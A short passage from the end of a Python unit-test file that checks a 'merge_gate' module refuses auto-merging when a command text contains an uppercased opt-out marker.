        with self.assertRaises(merge_gate.Refused) as caught:
            merge_gate.check_command("Intro\n" + self.CHECK + "\n\n- " + OPT_OUT.upper() + "\n")
        self.assertIn("no auto-merge", str(caught.exception))


if __name__ == "__main__":
    unittest.main()
